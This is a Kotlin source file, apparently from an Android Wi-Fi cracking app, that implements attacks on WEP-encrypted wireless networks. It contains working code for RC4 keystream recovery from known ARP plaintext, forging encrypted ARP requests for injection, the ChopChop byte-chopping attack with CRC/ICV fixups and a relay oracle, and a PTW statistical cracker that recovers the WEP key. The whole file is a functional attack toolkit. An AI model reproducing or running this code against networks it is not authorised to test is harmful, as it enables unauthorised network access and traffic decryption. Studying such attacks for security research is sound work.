package li.power.app.wifitandroid.crack

import java.util.PriorityQueue
import java.util.zip.CRC32

object WepCrypto {
    val ARP_REQUEST_PLAINTEXT = byteArrayOf(
        0xAA.toByte(), 0xAA.toByte(), 0x03, 0x00, 0x00, 0x00, 0x08, 0x06,
        0x00, 0x01, 0x08, 0x00, 0x06, 0x04, 0x00, 0x01
    )
    const val CRC32_RESIDUE = 0x2144DF1C
    val WEP_KEYLENS = intArrayOf(5, 13)
    const val CRACK_READY_THRESHOLD = 10_000

    fun rc4Keystream(key: ByteArray, n: Int): ByteArray {
        val s = IntArray(256) { it }
        var j = 0
        for (i in 0 until 256) {
            j = (j + s[i] + (key[i % key.size].toInt() and 0xFF)) and 0xFF
            val t = s[i]; s[i] = s[j]; s[j] = t
        }
        val out = ByteArray(n)
        var i = 0; j = 0
        for (k in 0 until n) {
            i = (i + 1) and 0xFF
            j = (j + s[i]) and 0xFF
            val t = s[i]; s[i] = s[j]; s[j] = t
            out[k] = s[(s[i] + s[j]) and 0xFF].toByte()
        }
        return out
    }

    fun keystreamFromArpCipher(cipher: ByteArray): ByteArray {
        val n = minOf(cipher.size, ARP_REQUEST_PLAINTEXT.size)
        return ByteArray(n) { (cipher[it].toInt() xor ARP_REQUEST_PLAINTEXT[it].toInt()).toByte() }
    }

    fun crc32(data: ByteArray): Int {
        val c = CRC32(); c.update(data); return c.value.toInt()
    }

    fun icv(plaintext: ByteArray): ByteArray {
        val v = crc32(plaintext)
        return byteArrayOf((v and 0xFF).toByte(), ((v ushr 8) and 0xFF).toByte(), ((v ushr 16) and 0xFF).toByte(), ((v ushr 24) and 0xFF).toByte())
    }

    fun wepEncrypt(keystream: ByteArray, plaintext: ByteArray): ByteArray {
        val blob = plaintext + icv(plaintext)
        require(keystream.size >= blob.size) { "keystream too short" }
        return ByteArray(blob.size) { (blob[it].toInt() xor keystream[it].toInt()).toByte() }
    }

    fun arpRequestPlaintext(senderMac: ByteArray, senderIp: ByteArray, targetIp: ByteArray): ByteArray {
        require(senderMac.size == 6 && senderIp.size == 4 && targetIp.size == 4)
        val snapArp = byteArrayOf(0xAA.toByte(), 0xAA.toByte(), 0x03, 0x00, 0x00, 0x00, 0x08, 0x06)
        val arp = byteArrayOf(0x00, 0x01, 0x08, 0x00, 0x06, 0x04, 0x00, 0x01)
        return snapArp + arp + senderMac + senderIp + ByteArray(6) + targetIp
    }

    fun forgeArpRequest(keystream: ByteArray, senderMac: ByteArray, senderIp: ByteArray, targetIp: ByteArray): ByteArray =
        wepEncrypt(keystream, arpRequestPlaintext(senderMac, senderIp, targetIp))

    // CRC table / reverse byte helpers for ChopChop ICV fixup
    private val CRC_TABLE = IntArray(256) { n ->
        var c = n
        repeat(8) { c = if ((c and 1) != 0) (c ushr 1) xor 0xEDB88320.toInt() else c ushr 1 }
        c
    }
    private val CRC_REV_TOP = IntArray(256).also { rev ->
        for (i in 0 until 256) rev[(CRC_TABLE[i] ushr 24) and 0xFF] = i
    }

    private fun crcReg(data: ByteArray, start: Int = -1): Int {
        var reg = start
        for (byte in data) reg = (reg ushr 8) xor CRC_TABLE[(reg xor (byte.toInt() and 0xFF)) and 0xFF]
        return reg
    }

    private fun crcRaw(data: ByteArray): Int = crcReg(data, -1)
    private fun crcStd(data: ByteArray): Int = crcRaw(data) xor -1

    private fun reverseCrcByte(regAfter: Int, byte: Int): Int {
        val idx = CRC_REV_TOP[(regAfter ushr 24) and 0xFF]
        return (((regAfter xor CRC_TABLE[idx]) shl 8) and -1) or ((idx xor byte) and 0xFF)
    }

    private fun gf2Solve(cols: IntArray, yIn: Int): Int {
        val pivots = HashMap<Int, Pair<Int, Int>>()
        for (i in cols.indices) {
            var v = cols[i]; var tag = 1 shl i
            for (bit in 31 downTo 0) {
                if (((v ushr bit) and 1) == 0) continue
                val p = pivots[bit]
                if (p != null) { v = v xor p.first; tag = tag xor p.second }
                else { pivots[bit] = Pair(v, tag); break }
            }
        }
        var x = 0; var yv = yIn
        for (bit in 31 downTo 0) {
            if (((yv ushr bit) and 1) == 0) continue
            val p = pivots[bit] ?: continue
            yv = yv xor p.first; x = x xor p.second
        }
        return x
    }

    private fun patchZeros(zlen: Int, targetCrc: Int): ByteArray {
        val zeros = ByteArray(zlen + 4)
        val base = crcStd(zeros)
        val cols = IntArray(32) { i ->
            val b = zeros.copyOf()
            b[zlen + i / 8] = (1 shl (i % 8)).toByte()
            crcStd(b) xor base
        }
        return intToLeBytes(gf2Solve(cols, targetCrc xor base))
    }

    private fun intToLeBytes(v: Int): ByteArray =
        byteArrayOf((v and 0xFF).toByte(), ((v ushr 8) and 0xFF).toByte(), ((v ushr 16) and 0xFF).toByte(), ((v ushr 24) and 0xFF).toByte())

    fun chopLastByteAndFixup(body: ByteArray, plaintextGuess: Int): ByteArray {
        require(body.size >= 5) { "body too short to chop" }
        val n1 = body.size - 1
        val regP = CRC32_RESIDUE xor -1
        val regPchop = reverseCrcByte(regP, plaintextGuess and 0xFF)
        val crcPchop = regPchop xor -1
        val target = CRC32_RESIDUE xor crcPchop xor crcStd(ByteArray(n1))
        val corr = patchZeros(n1 - 4, target)
        val out = body.copyOfRange(0, n1)
        for (i in 0 until 4) out[n1 - 4 + i] = (out[n1 - 4 + i].toInt() xor corr[i].toInt()).toByte()
        return out
    }

    class PtwCracker(
        private val keylens: IntArray = WEP_KEYLENS,
        private val readyThreshold: Int = CRACK_READY_THRESHOLD
    ) {
        private val maxKeylen = keylens.maxOrNull() ?: 13
        private val votes = Array(3 + maxKeylen) { IntArray(256) }
        private var count = 0
        private val verify = ArrayList<Pair<ByteArray, ByteArray>>()

        val sampleCount: Int get() = count
        val ready: Boolean get() = count >= readyThreshold

        fun feed(iv: ByteArray, keystream: ByteArray) {
            if (iv.size < 3 || keystream.size < 2 + maxKeylen) return
            val s = IntArray(256) { it }
            var j = 0
            for (i in 0 until 3) {
                j = (j + s[i] + (iv[i].toInt() and 0xFF)) and 0xFF
                val t = s[i]; s[i] = s[j]; s[j] = t
            }
            val sinv = IntArray(256)
            for (x in 0 until 256) sinv[s[x]] = x
            var cum = j
            for (i in 3 until 3 + maxKeylen) {
                cum = (cum + s[i]) and 0xFF
                val ks = keystream[i - 1].toInt() and 0xFF
                val sigma = (sinv[(i - ks) and 0xFF] - cum) and 0xFF
                votes[i][sigma]++
            }
            count++
            if (verify.size < 16) verify.add(Pair(iv.copyOf(), keystream.copyOf()))
        }

        private fun keyFromSigmas(sigmas: IntArray): ByteArray {
            val key = ByteArray(sigmas.size)
            var prev = 0
            for (m in sigmas.indices) { key[m] = ((sigmas[m] - prev) and 0xFF).toByte(); prev = sigmas[m] }
            return key
        }

        private fun verifyKey(key: ByteArray): Boolean {
            if (verify.isEmpty()) return false
            val checks = verify.take(8)
            val need = 2 + key.size
            val mismatches = ArrayList<Int>()
            for ((idx, pair) in checks.withIndex()) {
                val (iv, ks) = pair
                val produced = rc4Keystream(iv + key, need)
                var ok = true
                val len = minOf(produced.size, ks.size)
                for (i in 0 until len) if (produced[i] != ks[i]) { ok = false; break }
                if (!ok) {
                    mismatches.add(idx)
                    if (mismatches.size > 1) return false
                }
            }
            for (idx in mismatches.reversed()) verify.removeAt(idx)
            return true
        }

        fun recover(): ByteArray? {
            if (count == 0) return null
            for (keylen in keylens) {
                val ranked = Array(keylen) { m ->
                    val i = 3 + m
                    (0 until 256).sortedByDescending { votes[i][it] }
                }
                val key = search(ranked, keylen)
                if (key != null) return key
            }
            return null
        }

        private fun search(ranked: Array<List<Int>>, keylen: Int): ByteArray? {
            data class State(val cost: Int, val ranks: IntArray)
            val heap = PriorityQueue<State>(compareBy { it.cost })
            val seen = HashSet<String>()
            fun keyOf(a: IntArray) = a.joinToString(",")
            val start = IntArray(keylen)
            heap.add(State(0, start)); seen.add(keyOf(start))
            var trials = 0
            while (heap.isNotEmpty() && trials < 100_000) {
                val st = heap.poll()!!
                val sigmas = IntArray(keylen) { ranked[it][st.ranks[it]] }
                trials++
                val key = keyFromSigmas(sigmas)
                if (verifyKey(key)) return key
                for (m in 0 until keylen) {
                    if (st.ranks[m] + 1 < 16) {
                        val nxt = st.ranks.copyOf(); nxt[m]++
                        val k = keyOf(nxt)
                        if (seen.add(k)) heap.add(State(nxt.sum(), nxt))
                    }
                }
            }
            return null
        }
    }
    // --- ChopChop offline core ---
    const val CHOP_FLOOR = 8
    const val CHOP_IP_MAX_WALL = 12
    const val CHOP_MAX_BRUTE_BYTES = 1
    private val KNOWN_SNAP = byteArrayOf(0xAA.toByte(), 0xAA.toByte(), 0x03, 0x00, 0x00, 0x00)
    private val ETHERTYPE_IP = byteArrayOf(0x08, 0x00)

    sealed class ChopResult {
        data class Recovered(val keystream: ByteArray) : ChopResult()
        object BadIcv : ChopResult()
        data class Failed(val wall: Int) : ChopResult()
    }

    /**
     * Chop `cipher` byte-by-byte using an abstract relay oracle (`probe(body)` returns the accepted
     * last plaintext byte, -1 for a relayed bad-ICV sentinel, or null at the drop-short wall), then
     * reconstruct the hidden head from known ARP/IP structure verified by the frame's own ICV.
     */
    suspend fun chopWithProbe(
        cipher: ByteArray,
        probe: suspend (ByteArray) -> Int?,
        shouldStop: () -> Boolean = { false },
        bruteBoundary: (suspend (Map<Int, Int>, Int) -> Int?)? = null
    ): ChopResult {
        require(cipher.size >= 40) { "cipher too short" }
        var body = cipher.copyOf()
        val ksMap = HashMap<Int, Int>()
        while (body.size > CHOP_FLOOR) {
            if (shouldStop()) return ChopResult.Failed(body.size)
            val guess = probe(body)
            if (guess == -1) return ChopResult.BadIcv
            if (guess == null) break
            val pos = body.size - 1
            ksMap[pos] = (body[pos].toInt() and 0xFF) xor (guess and 0xFF)
            body = chopLastByteAndFixup(body, guess)
        }
        var ks = recoverChopHead(cipher, ksMap, body.size, null)
        if (ks == null && bruteBoundary != null && body.size == ARP_REQUEST_PLAINTEXT.size + 1) {
            val boundary = bruteBoundary(ksMap, ARP_REQUEST_PLAINTEXT.size)
            if (boundary != null) ks = recoverChopHead(cipher, ksMap, body.size) { boundary }
        }
        return if (ks != null) ChopResult.Recovered(ks) else ChopResult.Failed(body.size)
    }

    /** Reconstruct the hidden keystream head [0..wall-1] from ARP or IP structure, verified by CRC. */
    fun recoverChopHead(cipher: ByteArray, ksMap: Map<Int, Int>, wallLen: Int, bruteLookup: ((Int) -> Int?)? = null): ByteArray? {
        val n = cipher.size
        if (wallLen < 0 || wallLen > n) return null
        fun ksWith(head: ByteArray, headLen: Int): IntArray {
            val ks = IntArray(n) { -1 }
            for ((p, v) in ksMap) if (p in 0 until n) ks[p] = v
            for (i in 0 until minOf(headLen, head.size)) ks[i] = (cipher[i].toInt() and 0xFF) xor (head[i].toInt() and 0xFF)
            return ks
        }
        fun crcOk(ks: IntArray): Boolean {
            val plain = ByteArray(n)
            for (i in 0 until n) {
                if (ks[i] < 0) return false
                plain[i] = ((cipher[i].toInt() and 0xFF) xor ks[i]).toByte()
            }
            return crc32(plain) == CRC32_RESIDUE
        }
        fun toBytes(ks: IntArray) = ByteArray(n) { ks[it].toByte() }
        val nknown = ARP_REQUEST_PLAINTEXT.size
        if (wallLen <= nknown) {
            val ks = ksWith(ARP_REQUEST_PLAINTEXT, wallLen)
            if (crcOk(ks)) return toBytes(ks)
        } else if (wallLen <= nknown + CHOP_MAX_BRUTE_BYTES) {
            val ks = ksWith(ARP_REQUEST_PLAINTEXT, nknown)
            val b = bruteLookup?.invoke(nknown)
            if (b != null) {
                ks[nknown] = b
                if (crcOk(ks)) return toBytes(ks)
            }
        }
        if (wallLen <= CHOP_IP_MAX_WALL) {
            val totLen = n - 12
            val vihls = if (wallLen > 8) 0x40..0x4F else 0x45..0x45
            val tosRange = if (wallLen > 9) 0..255 else 0..0
            for (vihl in vihls) {
                for (tos in tosRange) {
                    val head = KNOWN_SNAP + ETHERTYPE_IP + byteArrayOf(
                        (vihl and 0xFF).toByte(), (tos and 0xFF).toByte(),
                        ((totLen ushr 8) and 0xFF).toByte(), (totLen and 0xFF).toByte()
                    )
                    val ks = ksWith(head, wallLen)
                    if (crcOk(ks)) return toBytes(ks)
                }
            }
        }
        return null
    }

}
